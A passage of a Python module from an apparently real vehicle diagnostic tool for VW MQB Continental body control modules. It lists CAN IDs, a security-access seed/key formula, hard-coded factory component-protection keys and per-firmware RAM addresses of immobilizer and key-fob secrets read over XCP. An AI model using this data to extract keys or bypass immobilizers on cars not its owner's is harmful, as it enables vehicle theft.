"""VAG MQB 09 BCM (J519, Continental MPC5607B) Component Protection (IKA/GFA), XCP & WFS Ch 3 FFB key adaptation core."""

from __future__ import annotations

from typing import Any
import zlib

from contitool.core.fpke import FPKE_FFB_C16, analyze_fpke_dflash
from contitool.core.kombi import analyze_kombi_dflash, is_kombi_dflash, normalize_kombi_dflash_input
from contitool.i18n import tr

# ────────────────────────────── CAN Identifiers & Constants ──────────────────────────────

BCM_UDS_TX_ID = 0x70E  # Tester -> 09 BCM (ISO-TP CanTp Ch 0, strict DLC=8 with 0xAA pad)
BCM_UDS_RX_ID = 0x778  # 09 BCM -> Tester (ISO-TP CanTp Ch 0)
BCM_UDS_FUNC_ID = 0x700  # Functional broadcast -> 09 BCM (CanTp Ch 1)

BCM_XCP_TX_ID = 0x1BFC7600  # XCP Master -> 09 BCM (EA/0511 default; DD/0273 uses 0x1BFC6C00)
BCM_XCP_RX_ID = 0x1BFC7601  # 09 BCM -> XCP Master (EA/0511 default; DD/0273 uses 0x1BFC6C01)
BCM_XCP_DD_TX_ID = 0x1BFC6C00  # XCP Master -> 09 BCM (DD/0273)
BCM_XCP_DD_RX_ID = 0x1BFC6C01  # 09 BCM -> XCP Master (DD/0273)

BCM_WFS_TX_ID = 0x17F8140E  # WFS Master (0x14 Kombi) -> 09 BCM (0x0E) (CanTp Ch 3, 29-bit)
BCM_WFS_RX_ID = 0x17FA0E14  # 09 BCM (0x0E) -> WFS Master (0x14 Kombi) (CanTp Ch 3, 29-bit)

BCM_KS_TX_ID = 0x17FC010E  # KS Master (J533) -> 09 BCM (0x0E) (CanTp Ch 2, 29-bit)
BCM_KS_RX_ID = 0x17FE010E  # 09 BCM (0x0E) -> KS Master (J533) (CanTp Ch 2, 29-bit)

BCM_SA_ADDEND = 0x7A73  # Application UDS 27 03 / 27 04: key = (seed + 0x7A73) & 0xFFFFFFFF

# ROM derivation constant C16 (FPK_E 0x00197720 / V850E2 Kombi 0x0020BD50) for K_ffb = AES128_ECB_ENC(K_c, C16)
BCM_FFB_C16 = FPKE_FFB_C16

# ODIS DOP_TEXTTABLERadioFrequ2bit: (DID_0x0A65[0] >> 1) & 0x03
BCM_FREQUENCIES: dict[int, str] = {
    0x00: "No RF",
    0x01: "315 MHz",
    0x02: "433.92 MHz",
    0x03: "434.42 MHz",
}

BCM_CP_KEY_TYPE_IKA = 0x01  # UDS 2E 00BE (34-byte payload: C(K) || C(~K) || 01 00)
BCM_CP_KEY_TYPE_GFA = 0x02  # UDS 2E 00BD (34-byte payload: C(K) || C(~K) || 02 00)
# Fixed 16-byte AES check plaintext `b2` in BCM ROM (`0x00018E30` on SW 0112 / `0x000CE430` on SW 0273); NOT a Virgin IKA.
BCM_CP_AES_CHECK_PT = bytes.fromhex("03020304050607080807060504030201")
BCM_VIRGIN_IKA = BCM_CP_AES_CHECK_PT  # Legacy symbol retained only for backward import compatibility
# Continental 09 BCM (MPC5607B) factory Virgin IKA (16 B) stored in Flash ROM:
#   SW 0112 (5Q0937084S/AA/N/J/E): 0x000BA1D8
#   SW 0137 (5Q0937085AC/BD/F/J/M/Q): 0x000BA280
#   SW 0173 / 0175 / 0212 (5Q0937084BL/CJ/BQ/BC): 0x000FA2D4
BCM_CONTINENTAL_VIRGIN_IKA = bytes.fromhex("439312a4ef501d705328a64c28c72372")
VAG_SHARED_VIRGIN_IKA = bytes.fromhex("12cd2c891c9b3e92ee36fe7691aee244")
BCM_KNOWN_VIRGIN_IKAS: tuple[bytes, ...] = (
    BCM_CONTINENTAL_VIRGIN_IKA,
    VAG_SHARED_VIRGIN_IKA,
)

# NvM block IDs for 23 12 <nvm_id> 00 00 in Development Session (10 4F)
# Verified against both EA/0511 (`0x1234C..0x12700`, `FUN_000b8e26`/`FUN_000b8eaa`) and DD/0273 NvM descriptor tables:
BCM_NVM_FFB_KEY_ID = 0x02  # 16 B decrypted K_ffb (EA RAM 0x40005D24, DD RAM 0x40004356)
BCM_NVM_FFB_SLOT_MASKS_ID = 0x03  # 1 B FFB sync/error counter (EA RAM 0x40005D73, DD RAM 0x400043A5)
BCM_NVM_FFB_COUNTER_BASE_ID = 0x05  # NvM 0x05..0x0B: 7 x 4 B FFB Rolling Counters (BE, EA RAM 0x40005D50, DD RAM 0x40004382)
BCM_NVM_FFB_SYNC_BASE_ID = 0x0C  # NvM 0x0C..0x12: 7 x 1 B FFB sync status per slot (0=OK, 2=desync)
BCM_NVM_FFB_SERIAL_BASE_ID = 0x13  # NvM 0x13..0x19: 7 x 4 B FFB Serial IDs (BE, EA RAM 0x40005D34, DD RAM 0x40004366)
BCM_NVM_RF_ADAPT_ID = 0x1C  # 7 B DID 0x0A65 ((byte 0 >> 1) & 3 = RF freq code: 0..3)
BCM_NVM_CP_MISMATCH_ID = 0x62  # 2 B DID 0x03DE Component Protection mismatch counter

# NvM blocks excluded by UDS 0x23 (`0x0005D4E6`) and UDS 0x3D (`0x0005DAF6`): `(nvm_id - 0xD8) <= 5`
BCM_NVM_EXCLUDED_23_3D_IDS: frozenset[int] = frozenset(range(0xD8, 0xDE))
BCM_NVM_FFB_PROTECTED_IDS: frozenset[int] = frozenset({0x02, 0x03, *range(0x05, 0x1A)})

# 15 NvM blocks monitored by cyclic integrity monitor `0x000DC2C0` (ROM table @ `0x0001EE60` on EA/0511);
# rewriting via `3D 12` invokes `NvM_WriteBlock` (`0x000DC21A` -> `0x000DC186`) to recalculate FEE CRC and clear the RAM latch.
BCM_B2000_MONITORED_NVM_IDS: tuple[int, ...] = (
    0x2B,
    0x2C,
    0x2D,
    0x2E,
    0x31,
    0x32,
    0x33,
    0x34,
    0x3D,
    0x3E,
    0x3F,
    0x40,
    0x41,
    0x42,
    0x43,
)

# 14 unique parameterization / lighting / DTC-mask dataset NvM blocks (ROM table @ `0x00017C90` on EA/0511)
BCM_DATASET_NVM_IDS: tuple[int, ...] = (
    0x66,
    0xA1,
    0xA2,
    0xA3,
    0xA4,
    0xA5,
    0xA6,
    0xA7,
    0xA8,
    0xAA,
    0xAC,
    0xAD,
    0xB4,
    0xE2,
)

BCM_B2000_UDS_DTC_CODES: frozenset[int] = frozenset(
    {
        0x03100C,  # B200096
        0x03110E,  # B200044
        0x03120E,  # B200045
        0x03130E,  # B200004
        0x03160E,  # B200043
        0x031A0E,  # B200096
        0x08010C,  # B200096
        0x08020E,  # B200044
        0x08040E,  # B200045
        0x08070E,  # B200043
        0x08090E,  # B200009
        0x0B2D0E,  # B200004
    }
)

# ────────────────────────────── BCM Firmware Profiles ──────────────────────────────

BCM_PROFILES: dict[str, dict[str, Any]] = {
    "ea_0511": {
        "id": "ea_0511",
        "label": "5Q0 937 084 EA / 086 BH (SW 0511)",
        "sw_versions": ("0511",),
        "part_prefixes": ("5Q0937084EA", "5Q0937086BH", "5Q0937085C"),
        "xcp_tx_id": BCM_XCP_TX_ID,
        "xcp_rx_id": BCM_XCP_RX_ID,
        "r13": 0x40008004,
        "gfa_aes_buf": 0x40013232,
        "last_round_key_addr": 0x40013394,
        "gfa_working_addr": 0x4000028B,
        "ika_working_addr": 0x4000029B,
        "common_key_addr": 0x4000025B,
        "ffb_key_addr": 0x40000090,
        "ffb_nvm_key_addr": 0x40005D24,  # NvM 0x02: 16 B decrypted K_ffb RAM mirror
        "ffb_serials_addr": 0x40005D34,  # NvM 0x13..0x19: 7 x 4 B Serial IDs (BE)
        "ffb_counters_addr": 0x40005D50,  # NvM 0x05..0x0B: 7 x 4 B Rolling Counters (BE)
        "ffb_syncs_addr": 0x40005D6C,  # NvM 0x0C..0x12: 7 x 1 B sync status (0=OK, 2=desync)
        "ffb_freq_addr": 0x400092FE,  # NvM 0x1C (DID 0x0A65, 7 B @ r13 + 0x12FA)
        "wfs_rx_desc": 0x4000E13C,
        "wfs_rx_buf": 0x40005DE4,
        "selected_queue_addr": 0x40005FDC,
        "queue_base_addr": 0x40005FE0,
        "current_queue_addr": 0x40006048,
        "job_state_base_addr": 0x4000604C,
        "job3_state_addr": 0x4000604C + 3 * 0x11,  # 0x4000607F
        "queue_slots": 13,  # 13 * 8 = 0x68 B (0x40005FE0..0x40006047)
    },
    "dd_0273": {
        "id": "dd_0273",
        "label": "5Q0 937 084 DD / CG (SW 0273)",
        "sw_versions": ("0273",),
        "part_prefixes": ("5Q0937084DD", "5Q0937084CG", "5Q0937085B"),
        "xcp_tx_id": BCM_XCP_DD_TX_ID,
        "xcp_rx_id": BCM_XCP_DD_RX_ID,
        "r13": 0x40008004,
        "gfa_aes_buf": 0x4000F856,
        "last_round_key_addr": 0x4000F9B8,
        "gfa_working_addr": 0x40000287,
        "ika_working_addr": 0x40000297,
        "common_key_addr": 0x40000257,
        "ffb_key_addr": 0x400000A4,
        "ffb_nvm_key_addr": 0x40004356,  # NvM 0x02: 16 B decrypted K_ffb RAM mirror
        "ffb_serials_addr": 0x40004366,  # NvM 0x13..0x19: 7 x 4 B Serial IDs (BE)
        "ffb_counters_addr": 0x40004382,  # NvM 0x05..0x0B: 7 x 4 B Rolling Counters (BE)
        "ffb_syncs_addr": 0x4000439E,  # NvM 0x0C..0x12: 7 x 1 B sync status (0=OK, 2=desync)
        "ffb_freq_addr": 0x400072AE,
        "wfs_rx_desc": 0x4000AA0C,
        "wfs_rx_buf": 0x40004414,
        "selected_queue_addr": 0x40004608,
        "queue_base_addr": 0x4000460C,
        "current_queue_addr": 0x40004664,
        "job_state_base_addr": 0x40004668,
        "job3_state_addr": 0x40004668 + 3 * 0x11,  # 0x4000469B
        "queue_slots": 11,  # 11 * 8 = 0x58 B (0x4000460C..0x40004663)
    },
    # SW 0312: derived statically from the DH flash (5Q0937084DH/DG). Each address was translated
    # from dd_0273 through functions matched between the two builds, then confirmed on a car
    # (5Q0937084DH SW 0312: XCP key read OK, #164).
    "dg_0312": {
        "id": "dg_0312",
        "label": "5Q0 937 084 DG / DH / 085 CC (SW 0312)",
        "sw_versions": ("0312",),
        "part_prefixes": ("5Q0937084DG", "5Q0937084DH", "5Q0937085CC", "5Q0937085BG", "5Q0937086BM"),
        "xcp_tx_id": BCM_XCP_TX_ID,  # flash ID table holds 0x1BFC7600; xcp_connect also probes 0x1BFC6C00
        "xcp_rx_id": BCM_XCP_RX_ID,
        "r13": 0x40008004,
        "gfa_aes_buf": 0x400131E2,  # AES ctx 0x400131D0 (setup 0xdd3c6, = DD 0x4000F844) + 0x12
        "last_round_key_addr": 0x40013344,  # gfa_aes_buf + 0x162 (same spacing as EA/DD)
        "gfa_working_addr": 0x4000028B,  # keymgr 0xd05e2 type 1
        "ika_working_addr": 0x4000029B,  # keymgr 0xd05e2 type 3
        "common_key_addr": 0x4000025B,  # K2 := ~IKA (writer 0xcfedc, byte-identical to DD 0xc1ba8)
        "ffb_key_addr": 0x400000A4,  # 8 matched functions agree
        "ffb_nvm_key_addr": 0x40005CC6,  # NvM 0x02 (10 matched functions agree)
        "ffb_serials_addr": 0x40005CD6,  # NvM 0x13..0x19 (nvm_key + 0x10, as EA/DD)
        "ffb_counters_addr": 0x40005CF2,  # NvM 0x05..0x0B (nvm_key + 0x2C, as EA/DD)
        "ffb_syncs_addr": 0x40005D0E,  # NvM 0x0C..0x12 (nvm_key + 0x48, as EA/DD)
        "ffb_freq_addr": 0x4000929A,  # NvM 0x1C (4 matched functions agree)
        "wfs_rx_desc": 0x4000E0EC,
        "wfs_rx_buf": 0x40005D86,
        "selected_queue_addr": 0x40005F80,
        "queue_base_addr": 0x40005F84,
        "current_queue_addr": 0x40005FEC,
        "job_state_base_addr": 0x40005FF0,
        "job3_state_addr": 0x40005FF0 + 3 * 0x11,  # 0x40006023
        "queue_slots": 13,  # 13 * 8 = 0x68 B (0x40005F84..0x40005FEB)
    },
    "cq_0253": {
        "id": "cq_0253",
        "label": "5Q0 937 084 CQ / CL / CM / CP / 085 BN (SW 0253)",
        "sw_versions": ("0253",),
        "part_prefixes": ("5Q0937084CQ", "5Q0937084CL", "5Q0937084CM", "5Q0937084CP", "5Q0937085BN"),
        "xcp_tx_id": BCM_XCP_TX_ID,
        "xcp_rx_id": BCM_XCP_RX_ID,
        "r13": 0x40008004,
        "gfa_aes_buf": 0x4000F2FE,
        "last_round_key_addr": 0x4000F460,
        "gfa_working_addr": 0x4000025B,
        "ika_working_addr": 0x4000026B,
        "common_key_addr": 0x4000023B,
        "ffb_key_addr": 0x400000A4,
        "ffb_nvm_key_addr": 0x400042CC,  # NvM 0x02: 16 B decrypted K_ffb RAM mirror
        "ffb_serials_addr": 0x400042DC,  # NvM 0x13..0x19: 7 x 4 B Serial IDs (BE)
        "ffb_counters_addr": 0x400042F8,  # NvM 0x05..0x0B: 7 x 4 B Rolling Counters (BE)
        "ffb_syncs_addr": 0x40004314,  # NvM 0x0C..0x12: 7 x 1 B sync status (0=OK, 2=desync)
        "ffb_freq_addr": 0x4000704F,  # NvM 0x1C (DID 0x0A65, 7 B)
        "wfs_rx_desc": 0x4000A584,
        "wfs_rx_buf": 0x4000438A,
        "selected_queue_addr": 0x40004580,
        "queue_base_addr": 0x40004584,
        "current_queue_addr": 0x400045C4,
        "job_state_base_addr": 0x400045C8,
        "job3_state_addr": 0x400045C8 + 3 * 0x11,  # 0x400045FB
        "queue_slots": 8,  # 8 * 8 = 0x40 B (0x40004584..0x400045C3)
    },
    "cg_0236": {
        "id": "cg_0236",
        "label": "5Q0 937 084 CG / CF / CE / CD (SW 0236)",
        "sw_versions": ("0236",),
        "part_prefixes": ("5Q0937084CE", "5Q0937084CF", "5Q0937084CD"),
        "xcp_tx_id": BCM_XCP_TX_ID,
        "xcp_rx_id": BCM_XCP_RX_ID,
        "r13": 0x40008004,
        "gfa_aes_buf": 0x4000EAAE,
        "last_round_key_addr": 0x4000EC10,
        "gfa_working_addr": 0x40000257,
        "ika_working_addr": 0x40000267,
        "common_key_addr": 0x40000237,
        "ffb_key_addr": 0x400000A4,
        "ffb_nvm_key_addr": 0x40003FCE,  # NvM 0x02: 16 B decrypted K_ffb RAM mirror
        "ffb_serials_addr": 0x40003FDE,  # NvM 0x13..0x19: 7 x 4 B Serial IDs (BE)
        "ffb_counters_addr": 0x40003FFA,  # NvM 0x05..0x0B: 7 x 4 B Rolling Counters (BE)
        "ffb_syncs_addr": 0x40004016,  # NvM 0x0C..0x12: 7 x 1 B sync status (0=OK, 2=desync)
        "ffb_freq_addr": 0x40006B79,  # NvM 0x1C (DID 0x0A65, 7 B)
        "wfs_rx_desc": 0x40009E84,
        "wfs_rx_buf": 0x4000408C,
        "selected_queue_addr": 0x40004280,
        "queue_base_addr": 0x40004284,
        "current_queue_addr": 0x400042C4,
        "job_state_base_addr": 0x400042C8,
        "job3_state_addr": 0x400042C8 + 3 * 0x11,  # 0x400042FB
        "queue_slots": 8,  # 8 * 8 = 0x40 B (0x40004284..0x400042C3)
    },
    "bq_0212": {
        "id": "bq_0212",
        "label": "5Q0 937 084 BQ / BC (SW 0212)",
        "sw_versions": ("0212",),
        "part_prefixes": ("5Q0937084BQ", "5Q0937084BC"),
        "xcp_tx_id": BCM_XCP_TX_ID,
        "xcp_rx_id": BCM_XCP_RX_ID,
        "r13": 0x40008004,
        "gfa_aes_buf": 0x4000D782,
        "last_round_key_addr": 0x4000D8E4,
        "gfa_working_addr": 0x40000237,
        "ika_working_addr": 0x40000247,
        "common_key_addr": 0x40000217,
        "ffb_key_addr": 0x40000054,
        "ffb_nvm_key_addr": 0x40003EE8,  # NvM 0x02: 16 B decrypted K_ffb RAM mirror
        "ffb_serials_addr": 0x40003EF8,  # NvM 0x13..0x19: 7 x 4 B Serial IDs (BE)
        "ffb_counters_addr": 0x40003F14,  # NvM 0x05..0x0B: 7 x 4 B Rolling Counters (BE)
        "ffb_syncs_addr": 0x40003F30,  # NvM 0x0C..0x12: 7 x 1 B sync status (0=OK, 2=desync)
        "ffb_freq_addr": 0x400058BC,
        "wfs_rx_desc": 0x40008CC0,
        "wfs_rx_buf": 0x40003FA6,
        "selected_queue_addr": 0x4000419C,
        "queue_base_addr": 0x400041A0,
        "current_queue_addr": 0x400041E0,
        "job_state_base_addr": 0x400041E4,
        "job3_state_addr": 0x400041E4 + 3 * 0x11,  # 0x40004217
        "queue_slots": 8,  # 8 * 8 = 0x40 B (0x400041A0..0x400041DF)
    },
    "bl_0175": {
        "id": "bl_0175",
        "label": "5Q0 937 084 BL / CJ / AN / AL (SW 0173 / 0175)",
        "sw_versions": ("0173", "0175"),
        "part_prefixes": ("5Q0937084BL", "5Q0937084CJ", "5Q0937084AN", "5Q0937084AL"),
        "xcp_tx_id": BCM_XCP_TX_ID,
        "xcp_rx_id": BCM_XCP_RX_ID,
        "r13": 0x40008004,
        "gfa_aes_buf": 0x40006402,
        "last_round_key_addr": 0x40006564,
        "gfa_working_addr": 0x4000E170,  # ptr[1] (ID 100): Soft-SHE Slot 1 (GFA)
        "ika_working_addr": 0x4000E190,  # ptr[0] (ID 0): Soft-SHE Slot 3 / NvM 0x69 personalized IKA (2E 00BE/00BD @ 0xA6858; 0x4000E180 is ptr[3] ROM const 0302..0201)
        "common_key_addr": 0x4000E1A0,  # ptr[2] (ID 102): Soft-SHE Slot 0
        "ffb_key_addr": 0x40007BE8,
        "ffb_nvm_key_addr": 0x40007BE8,  # NvM 0x02: 16 B decrypted K_ffb RAM mirror
        "ffb_serials_addr": 0x40007BF8,  # NvM 0x13..0x19: 7 x 4 B Serial IDs (BE)
        "ffb_counters_addr": 0x40007C14,  # NvM 0x05..0x0B: 7 x 4 B Rolling Counters (BE)
        "ffb_syncs_addr": 0x40007C30,  # NvM 0x0C..0x12: 7 x 1 B sync status (0=OK, 2=desync)
        "ffb_freq_addr": 0x400094EC,
        "wfs_rx_desc": 0x4000BD74,
        "wfs_rx_buf": 0x40007CA3,
        "selected_queue_addr": 0x40007E98,
        "queue_base_addr": 0x40007E9C,
        "current_queue_addr": 0x40007EDC,
        "job_state_base_addr": 0x40007EE0,
        "job3_state_addr": 0x40007EE0 + 3 * 0x11,  # 0x40007F13
        "queue_slots": 8,  # 8 * 8 = 0x40 B (0x40007E9C..0x40007EDB)
    },
    "ac_0137": {
        "id": "ac_0137",
        "label": "5Q0 937 085 AC / BD / F / J / M / Q / T (SW 0137)",
        "sw_versions": ("0137",),
        "part_prefixes": (
            "5Q0937085AC",
            "5Q0937085BD",
            "5Q0937085F",
            "5Q0937085J",
            "5Q0937085M",
            "5Q0937085Q",
        ),
        "xcp_tx_id": BCM_XCP_TX_ID,
        "xcp_rx_id": BCM_XCP_RX_ID,
        "r13": 0x40008004,
        "gfa_aes_buf": 0x40006DFE,
        "last_round_key_addr": 0x40006F60,
        "gfa_working_addr": 0x4000E4D8,  # ptr[1] (ID 100): Soft-SHE Slot 1 (GFA)
        "ika_working_addr": 0x4000E4F8,  # ptr[0] (ID 0): Soft-SHE Slot 3 / NvM 0x69 personalized IKA (2E 00BE/00BD @ 0xA0856; 0x4000E4E8 is ptr[3] ROM const 0302..0201)
        "common_key_addr": 0x4000E508,  # ptr[2] (ID 102): Soft-SHE Slot 0
        "ffb_key_addr": 0x400084E8,
        "ffb_nvm_key_addr": 0x400084E8,  # NvM 0x02: 16 B decrypted K_ffb RAM mirror
        "ffb_serials_addr": 0x400084F8,  # NvM 0x13..0x19: 7 x 4 B Serial IDs (BE)
        "ffb_counters_addr": 0x40008514,  # NvM 0x05..0x0B: 7 x 4 B Rolling Counters (BE)
        "ffb_syncs_addr": 0x40008530,  # NvM 0x0C..0x12: 7 x 1 B sync status (0=OK, 2=desync)
        "ffb_freq_addr": 0x40009D68,
        "wfs_rx_desc": 0x4000C1B4,
        "wfs_rx_buf": 0x400085A1,
        "selected_queue_addr": 0x40008798,
        "queue_base_addr": 0x4000879C,
        "current_queue_addr": 0x400087DC,
        "job_state_base_addr": 0x400087E0,
        "job3_state_addr": 0x400087E0 + 3 * 0x11,  # 0x40008813
        "queue_slots": 8,  # 8 * 8 = 0x40 B (0x4000879C..0x400087DB)
    },
    "s_0112": {
        "id": "s_0112",
        "label": "5Q0 937 084 S / N / J / E / AA (SW 0112)",
        "sw_versions": ("0112",),
        "part_prefixes": ("5Q0937084S", "5Q0937084N", "5Q0937084J", "5Q0937084E", "5Q0937084AA", "5Q0937086AJ"),
        "xcp_tx_id": BCM_XCP_TX_ID,
        "xcp_rx_id": BCM_XCP_RX_ID,
        "r13": 0x40008004,
        "gfa_aes_buf": 0x40006586,
        "last_round_key_addr": 0x400066E8,
        "gfa_working_addr": 0x4000C46C,  # ptr[1] (ID 100): Soft-SHE Slot 1 (GFA)
        "ika_working_addr": 0x4000C48C,  # ptr[0] (ID 0): Soft-SHE Slot 3 / NvM 0x69 personalized IKA (2E 00BE/00BD @ 0x90CFC; 0x4000C47C is ptr[3] ROM const 0302..0201)
        "common_key_addr": 0x4000C49C,  # ptr[2] (ID 102): Soft-SHE Slot 0
        "ffb_key_addr": 0x400078AE,
        "ffb_nvm_key_addr": 0x400078AE,  # NvM 0x02: 16 B decrypted K_ffb RAM mirror
        "ffb_serials_addr": 0x400078BE,  # NvM 0x13..0x19: 7 x 4 B Serial IDs (BE)
        "ffb_counters_addr": 0x400078DA,  # NvM 0x05..0x0B: 7 x 4 B Rolling Counters (BE)
        "ffb_syncs_addr": 0x400078F6,  # NvM 0x0C..0x12: 7 x 1 B sync status (0=OK, 2=desync)
        "ffb_freq_addr": 0x40009018,
        "wfs_rx_desc": 0x40007918,
        "wfs_rx_buf": 0x40007955,
        "selected_queue_addr": 0x40007AC0,
        "queue_base_addr": 0x40007AC4,
        "current_queue_addr": 0x40007B0C,
        "job_state_base_addr": 0x40007B10,
        "job3_state_addr": 0x40007B10 + 3 * 0x11,  # 0x40007B43
        "queue_slots": 9,  # 9 * 8 = 0x48 B (0x40007AC4..0x40007B0B)
    },
}


def bcm_get_profile(profile_id: str) -> dict[str, Any]:
    """Return a copy of the BCM firmware profile dict (`'ea_0511'`, `'dg_0312'`, `'dd_0273'`, `'cq_0253'`, `'cg_0236'`, `'bq_0212'`, `'bl_0175'`, `'ac_0137'`, or `'s_0112'`)."""
    key = (profile_id or "").strip().lower()
    if key in ("ea", "0511", "ea_0511", "5q0937084ea", "5q0937086bh", "5q0937085c"):
        return {**BCM_PROFILES["ea_0511"], "matched": True}
    if key in ("dd", "cg", "0273", "dd_0273", "5q0937084dd", "5q0937084cg", "5q0937085b"):
        return {**BCM_PROFILES["dd_0273"], "matched": True}
    if key in (
        "dg",
        "dh",
        "0312",
        "dg_0312",
        "5q0937084dg",
        "5q0937084dh",
        "5q0937085cc",
        "5q0937085bg",
        "5q0937086bm",
    ):
        return {**BCM_PROFILES["dg_0312"], "matched": True}
    if key in (
        "cq",
        "cl",
        "cm",
        "cp",
        "0253",
        "cq_0253",
        "bn_0253",
        "5q0937084cq",
        "5q0937084cl",
        "5q0937084cm",
        "5q0937084cp",
        "5q0937085bn",
    ):
        return {**BCM_PROFILES["cq_0253"], "matched": True}
    if key in (
        "ce",
        "cf",
        "cd",
        "0236",
        "cg_0236",
        "ce_0236",
        "5q0937084ce",
        "5q0937084cf",
        "5q0937084cd",
    ):
        return {**BCM_PROFILES["cg_0236"], "matched": True}
    if key in ("bq", "bc", "0212", "bq_0212", "5q0937084bq", "5q0937084bc"):
        return {**BCM_PROFILES["bq_0212"], "matched": True}
    if key in (
        "bl",
        "cj",
        "an",
        "al",
        "0173",
        "0175",
        "bl_0175",
        "bl_0173",
        "cj_0175",
        "5q0937084bl",
        "5q0937084cj",
        "5q0937084an",
        "5q0937084al",
    ):
        return {**BCM_PROFILES["bl_0175"], "matched": True}
    if key in (
        "ac",
        "0137",
        "ac_0137",
        "5q0937085ac",
        "5q0937085bd",
        "5q0937085f",
        "5q0937085j",
        "5q0937085m",
        "5q0937085q",
        "5q0937085t",
    ):
        return {**BCM_PROFILES["ac_0137"], "matched": True}
    if key in (
        "s",
        "aa",
        "0112",
        "s_0112",
        "5q0937084s",
        "5q0937084n",
        "5q0937084j",
        "5q0937084e",
        "5q0937084aa",
        "5q0937086aj",
    ):
        return {**BCM_PROFILES["s_0112"], "matched": True}
    if key in BCM_PROFILES:
        return {**BCM_PROFILES[key], "matched": True}
    raise ValueError(f"Unknown BCM firmware profile: {profile_id!r}")


def bcm_detect_profile(
    ident: dict[str, Any] | list[dict[str, str]] | None = None,
    *,
    sw_version: str = "",
    part_number: str = "",
    sw_profile: str | None = None,
) -> dict[str, Any]:
    """Detect BCM RAM profile (`'ea_0511'`, `'dg_0312'`, `'dd_0273'`, `'cq_0253'`, `'cg_0236'`, `'bq_0212'`, `'bl_0175'`, `'ac_0137'`, or `'s_0112'`) from UDS identification or explicit profile ID."""
    if sw_profile:
        return bcm_get_profile(sw_profile)

    pn, sw = _extract_bcm_pn_sw(
        ident,
        sw_version=sw_version,
        part_number=part_number,
        include_hw_fallback=False,
    )
    pn_norm = "".join(pn.split()).upper()

    for prof in BCM_PROFILES.values():
        if sw and sw in prof["sw_versions"]:
            return {**prof, "matched": True}
    if not sw and pn_norm:
        for prof in BCM_PROFILES.values():
            if pn_norm in prof["part_prefixes"]:
                return {**prof, "matched": True}
    return {**BCM_PROFILES["ea_0511"], "matched": False}


def _extract_bcm_pn_sw(
    ident_or_passport: dict[str, Any] | list[dict[str, str]] | None = None,
    *,
    sw_version: str = "",
    part_number: str = "",
    include_hw_fallback: bool = True,
) -> tuple[str, str]:
    pn = part_number.strip()
    sw = sw_version.strip()
    if isinstance(ident_or_passport, list):
        vals = {str(it.get("did", "")).upper(): str(it.get("value", "")).strip() for it in ident_or_passport}
        if not pn:
            pn = vals.get("F187") or (vals.get("F191") if include_hw_fallback else "") or ""
        if not sw:
            sw = vals.get("F189") or ""
    elif isinstance(ident_or_passport, dict):
        if not pn:
            pn = str(
                ident_or_passport.get("part_number")
                or ident_or_passport.get("F187")
                or (
                    (ident_or_passport.get("hw_part_number") or ident_or_passport.get("F191"))
                    if include_hw_fallback
                    else ""
                )
                or ""
            ).strip()
        if not sw:
            sw = str(ident_or_passport.get("sw_version") or ident_or_passport.get("F189") or "").strip()
    return pn, sw


def bcm_is_non_continental(
    ident_or_passport: dict[str, Any] | list[dict[str, str]] | None = None,
) -> bool:
    """Return True when UDS metadata (`F19E` ASAM/ODX, `F197` system name, or `F17C` FAZIT) identifies a Bosch BCM."""
    odx = ""
    sys_name = ""
    fazit = ""
    if isinstance(ident_or_passport, list):
        vals = {str(it.get("did", "")).upper(): str(it.get("value", "")).strip() for it in ident_or_passport}
        odx = vals.get("F19E", "")
        sys_name = vals.get("F197", "")
        fazit = vals.get("F17C", "")
    elif isinstance(ident_or_passport, dict):
        odx = str(
            ident_or_passport.get("asam_odx")
            or ident_or_passport.get("odx_file_id")
            or ident_or_passport.get("odx")
            or ident_or_passport.get("F19E")
            or ""
        ).strip()
        sys_name = str(ident_or_passport.get("system_name") or ident_or_passport.get("F197") or "").strip()
        fazit = str(
            ident_or_passport.get("fazit")
            or ident_or_passport.get("fazit_id")
            or ident_or_passport.get("F17C")
            or ""
        ).strip()
    odx_u = odx.upper()
    sys_u = sys_name.upper()
    fazit_u = fazit.upper()
    return "BOSC" in odx_u or "BOSC" in sys_u or fazit_u.startswith("ZSC")


def bcm_support_info(
    ident_or_passport: dict[str, Any] | list[dict[str, str]] | None = None,
    *,
    sw_version: str = "",
    part_number: str = "",
    sw_profile: str | None = None,
) -> dict[str, Any]:
    """Return official support status and a clear `(PN + SW)` warning for a `09 BCM` unit without blocking UDS reads."""
    pn, sw = _extract_bcm_pn_sw(ident_or_passport, sw_version=sw_version, part_number=part_number)
    non_conti = bcm_is_non_continental(ident_or_passport)
    profile = bcm_detect_profile(
        ident_or_passport,
        sw_version=sw_version,
        part_number=part_number,
        sw_profile=sw_profile,
    )
    if not pn and not sw and not non_conti:
        return {
            "verified": True,
            "non_continental": False,
            "profile_id": str(profile["id"]),
            "part_number": "",
            "sw_version": "",
            "warning": None,
            "tone": "ok",
        }
    verified = bool(profile.get("matched", False)) and not non_conti
    warning: str | None = None
    if non_conti:
        unit_id = (
            tr("common.part_with_version", pn=pn, sw=sw)
            if pn and sw
            else pn or tr("common.software_with_version", sw=sw) or 'Bosch BCM'
        )
        warning = tr(
            "core.bcm.09_bcm_unit_unit_id_manufactured_bosch",
            unit_id=unit_id,
        )
    elif not verified:
        unit_id = (
            tr("common.part_with_version", pn=pn, sw=sw)
            if pn and sw
            else pn or tr("common.software_with_version", sw=sw)
        )
        warning = tr(
            "core.bcm.unit_unit_id_not_officially_supported_you",
            unit_id=unit_id,
        )
    return {
        "verified": verified,
        "non_continental": non_conti,
        "profile_id": str(profile["id"]),
        "part_number": pn,
        "sw_version": sw,
        "warning": warning,
        "tone": "ok" if verified else "warn",
    }


# ────────────────────────────── Pure-Python AES-128 ECB & Final-Round Reconstruction ──────────────────────────────

_AES_SBOX: tuple[int, ...] = (
    0x63, 0x7C, 0x77, 0x7B, 0xF2, 0x6B, 0x6F, 0xC5, 0x30, 0x01, 0x67, 0x2B, 0xFE, 0xD7, 0xAB, 0x76,
    0xCA, 0x82, 0xC9, 0x7D, 0xFA, 0x59, 0x47, 0xF0, 0xAD, 0xD4, 0xA2, 0xAF, 0x9C, 0xA4, 0x72, 0xC0,
    0xB7, 0xFD, 0x93, 0x26, 0x36, 0x3F, 0xF7, 0xCC, 0x34, 0xA5, 0xE5, 0xF1, 0x71, 0xD8, 0x31, 0x15,
    0x04, 0xC7, 0x23, 0xC3, 0x18, 0x96, 0x05, 0x9A, 0x07, 0x12, 0x80, 0xE2, 0xEB, 0x27, 0xB2, 0x75,
    0x09, 0x83, 0x2C, 0x1A, 0x1B, 0x6E, 0x5A, 0xA0, 0x52, 0x3B, 0xD6, 0xB3, 0x29, 0xE3, 0x2F, 0x84,
